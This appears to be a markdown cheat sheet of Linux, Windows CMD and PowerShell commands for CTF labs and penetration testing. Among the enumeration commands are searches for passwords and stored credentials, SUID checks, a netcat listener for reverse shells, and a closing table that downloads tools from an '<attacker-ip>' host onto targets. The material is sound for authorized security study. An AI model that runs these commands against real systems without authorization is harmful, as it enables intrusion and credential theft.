# 🐧🪟 Linux & Windows Commands Cheat Sheet

> **Offensive Security, CTF & VAPT Quick-Reference**
>
> A structured cheat sheet of essential **Linux**, **Windows CMD**, and **PowerShell** commands commonly used during enumeration, penetration testing, privilege escalation, and CTF labs.

## 📑 Table of Contents

* [🐧 Linux Commands](#-linux-commands)

* [🪟 Windows CMD Commands](#-windows-cmd-commands)

* [⚡ PowerShell Commands](#-powershell-commands)

* [🔄 Quick Side-by-Side Comparison](#-quick-side-by-side-comparison)

* [🚀 Bonus: Quick File Transfers](#-bonus-quick-file-transfers)

## 🐧 Linux Commands

### 📁 File & Directory Navigation

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 1 | `pwd` | Show current working directory (file & user path) | 
| 2 | `ls -la` | List all files and folders, including hidden files | 
| 3 | `cd /path` | Change directory | 
| 4 | `cat <file.txt>` | View the contents of a file | 
| 5 | `less <file.txt>` | Read a large file page by page | 
| 6 | `head -n 20 <file>` / `tail -n 20 <file>` | Show the first or last 20 lines of a file (great for logs) | 
| 7 | `cp <source> <dest>` | Copy files or directories | 
| 8 | `mv <source> <dest>` | Move or rename files and directories | 
| 9 | `mkdir <dir_name>` | Create a new directory | 
| 10 | `rm <file_name>` | Delete a file | 
| 11 | `rm -rf <dir_name>` | Recursively force-remove an entire directory | 
| 12 | `find / -name "<filename*>" 2>/dev/null` | Search for files across all directories from `/` (hiding permission errors) | 
| 13 | `grep "password" file.txt` | Search for text inside a file | 
| 14 | `grep -rnw '/path' -e 'password'` | Recursively search for exact words inside files in a directory | 
| 15 | `cat hello.txt \| grep "pass"` | Pipe command output into `grep` to filter text | 
| 16 | `file <filename>` | Identify the true file type (binary, script, image, archive, etc.) | 
| 17 | `strings <binary>` | Extract readable ASCII text from binaries or unknown files | 
| 18 | `tar -xvf <file.tar.gz>` / `unzip <file.zip>` | Extract `.tar` / `.tar.gz` or `.zip` archives | 
| 19 | `base64 <file>` / `base64 -d` | Encode or decode Base64 strings/files | 

### 👤 Users, Permissions & System Enumeration

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 20 | `whoami` | Show the current user on the shell | 
| 21 | `id` | Display current user ID (UID), group ID (GID), and groups | 
| 22 | `sudo -l` | Check commands the current user is permitted to run with `sudo` | 
| 23 | `cat /etc/passwd` | List all local user accounts on the system | 
| 24 | `hostname` | Display the machine's computer name | 
| 25 | `uname -a` | Show OS, kernel version, and system architecture | 
| 26 | `cat /etc/os-release` | Display detailed Linux distribution and version info | 
| 27 | `ps aux` | List all running processes | 
| 28 | `kill -9 <PID>` | Force-terminate a running process by its PID | 
| 29 | `chmod 600 <file>` | Change file/group permissions (`600` = owner read & write only) | 
| 30 | `chmod +x <script.sh>` | Make a script or binary executable | 
| 31 | `chown user:group <file>` | Change the owner and group of a file | 
| 32 | `env` | Display environment variables (often hides API keys/credentials) | 
| 33 | `history` | View previously executed commands in the current shell | 
| 34 | `crontab -l` / `cat /etc/crontab` | List scheduled cron jobs (useful for privilege escalation) | 
| 35 | `find / -perm -u=s -type f 2>/dev/null` | Find **SUID** binaries (classic Linux PrivEsc check) | 
| 36 | `which python3` | Locate the full path of an installed executable/tool | 
| 37 | `df -h` / `lsblk` | View mounted disks, drives, and storage space | 

### 🌐 Networking & Remote Access

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 38 | `ss -tulpn` / `netstat -tulpn` | Show active listening ports (`-t` TCP, `-u` UDP, `-l` listening, `-p` process, `-n` numeric) | 
| 39 | `ip addr` / `ip a` / `ifconfig` | Display network interfaces & IP addresses (`ip addr` / `ip a` is modern) | 
| 40 | `ip route` / `ip r` | View network routing table information | 
| 41 | `arp -a` | Show ARP cache (discover other hosts on the local network) | 
| 42 | `cat /etc/hosts` | View/edit local hostname-to-IP mappings (essential for HTB/THM vhosts) | 
| 43 | `curl <url>` | Make HTTP requests or download content | 
| 44 | `wget <url>` | Download files directly from a web server | 
| 45 | `ssh user@<ip>` | Connect to a remote host via SSH (e.g., `ssh user@10.0.0.5`) | 
| 46 | `ssh -i id_rsa user@<ip>` | Connect via SSH using a private key (`chmod 600 id_rsa` first) | 
| 47 | `scp <file> user@<ip>:/path` | Securely copy files to/from a remote host over SSH | 
| 48 | `nc -lvnp <port>` | Start a Netcat listener on a port (commonly used for reverse shells) | 

---

## 🪟 Windows CMD Commands

### 🖥️ System, Users & Processes

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 1 | `hostname` | Display the system/computer name | 
| 2 | `whoami /all` | Show current user, groups, and **privileges** (check for `SeImpersonatePrivilege`) | 
| 3 | `systeminfo` | Show detailed OS, hotfixes, and system configuration information | 
| 4 | `net user` | List local user accounts | 
| 5 | `net user <username>` | View detailed info (groups, last logon) for a specific user | 
| 6 | `net localgroup` | Display local user groups | 
| 7 | `net localgroup administrators` | List all users in the local Administrators group | 
| 8 | `tasklist` | List running processes and their PIDs | 
| 9 | `taskkill /pid 2800 /f` | Force-terminate a running process by its PID (e.g., `2800`) | 
| 10 | `schtasks /query /fo LIST /v` | List scheduled tasks (useful for Windows PrivEsc) | 
| 11 | `cmdkey /list` | Check stored credentials in Windows Credential Manager | 
| 12 | `set` | Display environment variables | 
| 13 | `<command> /?` | Show help menu and documentation for a command | 

### 🌐 Networking

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 14 | `ipconfig` | Display basic IP address information | 
| 15 | `ipconfig /all` | Show full network configuration (DNS, MAC, DHCP, etc.) | 
| 16 | `netstat -ano` | Display active connections and listening ports with PIDs | 
| 17 | `arp -a` | Show ARP table to spot neighboring hosts on the subnet | 
| 18 | `route print` | Display the Windows network routing table | 
| 19 | `nslookup <ip or domain.com>` | Perform DNS lookups to resolve domain names or IP addresses | 
| 20 | `type C:\Windows\System32\drivers\etc\hosts` | View local hostname-to-IP mappings | 
| 21 | `net share` | List shared folders available on the machine | 

### 📁 File & Directory Management

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 22 | `dir` | List files and folders (equivalent to `ls` on Linux) | 
| 23 | `dir /a` | List all files and folders, including hidden ones | 
| 24 | `cd` | Change directory (or show current path if run with no arguments) | 
| 25 | `type <file.txt>` | Read and print the contents of a file | 
| 26 | `copy <src> <dest>` / `move <src> <dest>` | Copy or move files | 
| 27 | `del <file>` | Delete a file | 
| 28 | `where <python>` | Locate an executable or file in `PATH` (e.g., `python`) | 
| 29 | `where /R D:\ "artex*"` | Recursively (`/R`) search drive `D:\` for all files matching `"artex*"` | 
| 30 | `findstr /si "password" *.txt *.ini *.config` | Recursively search inside files for keywords like `password` | 
| 31 | `icacls <file_or_dir>` | View file/folder permissions (check for writable service binaries) | 
| 32 | `mkdir <dir_name>` | Create a new directory | 
| 33 | `rmdir /s /q <dir_name>` | Quietly remove a directory and all its contents | 
| 34 | `certutil -urlcache -split -f http://<ip>/<file> <file>` | Download a file over HTTP from a target machine | 

---

## ⚡ PowerShell Commands

| \# | Command | Description | 
| ----- | ----- | ----- | 
| 1 | `Get-Location` | Get the current working directory path | 
| 2 | `Get-ChildItem` (`-Force` for hidden) | List files and directories (equivalent to `ls` / `dir`) | 
| 3 | `Get-ChildItem -Recurse -Filter "*.txt"` | Recursively search for files matching a pattern | 
| 4 | `Get-Content <filename>` | Read the contents of a file | 
| 5 | `Select-String -Path "*.log" -Pattern "pass"` | Search for text inside files (equivalent to `grep`) | 
| 6 | `Get-Process` | View all currently running processes | 
| 7 | `Get-Service` | View all services and their running status | 
| 8 | `Get-NetIPAddress` | Display IP address and network interface configurations | 
| 9 | `Get-NetTCPConnection -State Listen` | Show active listening TCP ports and owning PIDs | 
| 10 | `Get-LocalUser` / `Get-LocalGroup` | List local user accounts and groups | 
| 11 | `Get-Acl <path>` | Inspect file or folder permissions (ACLs) | 
| 12 | `Get-ScheduledTask` | List scheduled tasks on the system | 
| 13 | `Get-HotFix` | List installed Windows updates/patches (for kernel exploit checks) | 
| 14 | `Test-NetConnection <ip> -Port <port>` | Check if a remote port is open (like a built-in `nc`/`telnet`) | 
| 15 | `Invoke-WebRequest -Uri <url> -OutFile <file>` | Download a file over HTTP/HTTPS (alias: `iwr`) | 
| 16 | `(Get-PSReadLineOption).HistorySavePath` | Find the saved PowerShell command history file (`ConsoleHost_history.txt`) | 
| 17 | `Get-Help <cmdlet>` | Show help documentation for a PowerShell cmdlet | 

---

## 🔄 Quick Side-by-Side Comparison

| Action | Linux | Windows CMD | PowerShell | 
| ----- | ----- | ----- | ----- | 
| Current directory | `pwd` | `cd` | `Get-Location` | 
| List files | `ls -la` | `dir /a` | `Get-ChildItem -Force` | 
| Read file | `cat file.txt` | `type file.txt` | `Get-Content file.txt` | 
| Find files | `find / -name file*` | `where /R C:\ "file*"` | `Get-ChildItem -Recurse` | 
| Search inside files | `grep -rn "pass" .` | `findstr /si "pass" *` | `Select-String -Pattern "pass"` | 
| File permissions | `ls -la` / `chmod` | `icacls <file>` | `Get-Acl <file>` | 
| Running processes | `ps aux` | `tasklist` | `Get-Process` | 
| IP configuration | `ip addr` | `ipconfig /all` | `Get-NetIPAddress` | 
| Listening ports | `ss -tulpn` | `netstat -ano` | `Get-NetTCPConnection -State Listen` | 
| Download file | `wget <url>` / `curl -O <url>` | `certutil -urlcache -f <url> <out>` | `iwr <url> -OutFile <out>` | 

---

## 🚀 Bonus: Quick File Transfers

| Method | Command |
| :--- | :--- |
| **Start HTTP server (Attacker / Linux)** | `python3 -m http.server 8000` |
| **Download on Linux target** | `wget http://<attacker-ip>:8000/tool` or `curl -O http://<attacker-ip>:8000/tool` |
| **Download on Windows target (CMD)** | `certutil -urlcache -split -f http://<attacker-ip>:8000/tool.exe tool.exe` |
| **Download on Windows target (PowerShell)** | `iwr http://<attacker-ip>:8000/tool.exe -OutFile tool.exe` |

---

*Built for authorized security assessments, CTF competitions, and educational research only.*
